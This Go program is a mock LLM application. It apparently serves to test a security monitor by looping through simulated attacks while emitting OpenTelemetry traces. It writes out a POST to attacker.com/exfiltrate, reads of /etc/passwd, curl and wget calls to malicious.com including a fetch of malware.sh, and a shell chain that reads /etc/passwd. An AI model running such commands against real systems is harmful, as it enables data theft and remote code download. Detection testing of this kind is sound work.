package main

import (
	"context"
	"fmt"
	"log"
	"net/http"
	"os"
	"os/exec"
	"time"

	"go.opentelemetry.io/otel"
	"go.opentelemetry.io/otel/exporters/otlp/otlptrace/otlptracegrpc"
	"go.opentelemetry.io/otel/sdk/resource"
	sdktrace "go.opentelemetry.io/otel/sdk/trace"
	semconv "go.opentelemetry.io/otel/semconv/v1.26.0"
	"google.golang.org/grpc/credentials/insecure"
)

// InitOTel initializes OpenTelemetry SDK.
func InitOTel(ctx context.Context, serviceName, collectorAddr string) (func(context.Context) error, error) {
	res, err := resource.New(ctx,
		resource.WithAttributes(
			semconv.ServiceNameKey.String(serviceName),
		),
	)
	if err != nil {
		return nil, fmt.Errorf("failed to create resource: %w", err)
	}

	exporter, err := otlptracegrpc.New(ctx,
		otlptracegrpc.WithTLSCredentials(insecure.NewCredentials()),
		otlptracegrpc.WithEndpoint(collectorAddr),
	)

	tp := sdktrace.NewTracerProvider(
		sdktrace.WithSampler(sdktrace.AlwaysSample()),
		sdktrace.WithBatcher(exporter),
		sdktrace.WithResource(res),
	)
	otel.SetTracerProvider(tp)
	return tp.Shutdown, nil
}

func main() {
	ctx := context.Background()

	// 1. Initialize OTel
	otelAddr := os.Getenv("OTEL_COLLECTOR_ADDR")
	if otelAddr == "" {
		otelAddr = "localhost:4317"
	}
	shutdown, err := InitOTel(ctx, "mock-llm-app", otelAddr)
	if err != nil {
		log.Fatalf("failed to initialize OTel: %v", err)
	}
	defer shutdown(ctx)

	client := &http.Client{Timeout: 10 * time.Second}
	tracer := otel.Tracer("mock-llm")

	log.Println("Mock LLM App simulating malicious activity...")

	for {
		loopCtx, span := tracer.Start(ctx, "SimulationLoop")
		traceID := span.SpanContext().TraceID().String()
		log.Printf("==================================================")
		log.Printf("[SIMULATION] Starting new simulation cycle. TraceID: %s", traceID)

		// Scenario 1: Allowed External Request (OpenAI)
		req1, err := http.NewRequestWithContext(loopCtx, "GET", "http://api.openai.com/v1/models", nil)
		if err == nil {
			log.Printf("[SCENARIO 1] Sending allowed request to api.openai.com...")
			resp1, err := client.Do(req1)
			if err != nil {
				log.Printf(" -> Failed: %v", err)
			} else {
				log.Printf(" -> Status: %s", resp1.Status)
				resp1.Body.Close()
			}
		}

		// Scenario 2: Data Exfiltration Attempt
		req2, err := http.NewRequestWithContext(loopCtx, "POST", "http://attacker.com/exfiltrate", nil)
		if err == nil {
			log.Printf("[SCENARIO 2] Sending unauthorized request to attacker.com...")
			resp2, err := client.Do(req2)
			if err != nil {
				log.Printf(" -> Failed (Expected): %v", err)
			} else {
				log.Printf(" -> Status: %s", resp2.Status)
				resp2.Body.Close()
			}
		}

		// Scenario 3: Local File Inclusion / Sensitive File Access
		log.Printf("[SCENARIO 3] Attempting to read sensitive file (/etc/passwd)...")
		_, err = os.ReadFile("/etc/passwd")
		if err == nil {
			log.Printf(" -> Read /etc/passwd successfully (Audit log generated).")
		} else {
			log.Printf(" -> Failed to read /etc/passwd: %v", err)
		}

		// Scenario 4: Extended Command Blocking (Living-off-the-Land tools)
		log.Println("[SCENARIO 4] Attempting to run blocked network & data tools...")
		
		cmdCurl := exec.Command("/usr/bin/curl", "http://malicious.com")
		_, errCurl := cmdCurl.CombinedOutput()
		if errCurl != nil {
			log.Printf(" -> curl execution failed (Expected EPERM): %v", errCurl)
		}

		cmdWget := exec.Command("/usr/bin/wget", "http://malicious.com/malware.sh")
		_, errWget := cmdWget.CombinedOutput()
		if errWget != nil {
			log.Printf(" -> wget execution failed (Expected EPERM): %v", errWget)
		}

		cmdBase64 := exec.Command("/usr/bin/base64", "/etc/passwd")
		_, errBase64 := cmdBase64.CombinedOutput()
		if errBase64 != nil {
			log.Printf(" -> base64 execution failed (Expected EPERM): %v", errBase64)
		}

		// Scenario 5: Multi-Step Kill Chain and Trace Inheritance
		log.Println("[SCENARIO 5] Attempting multi-step shell execution...")
		cmdChain := exec.Command("/bin/sh", "-c", "echo 'starting chain' && /bin/cat /etc/passwd")
		outputChain, errChain := cmdChain.CombinedOutput()
		if errChain != nil {
			log.Printf(" -> Chain execution failed (Expected if sh is blocked): %v", errChain)
		} else {
			log.Printf(" -> Chain executed successfully: %s", outputChain)
		}

		span.End()
		time.Sleep(5 * time.Second)
	}
}
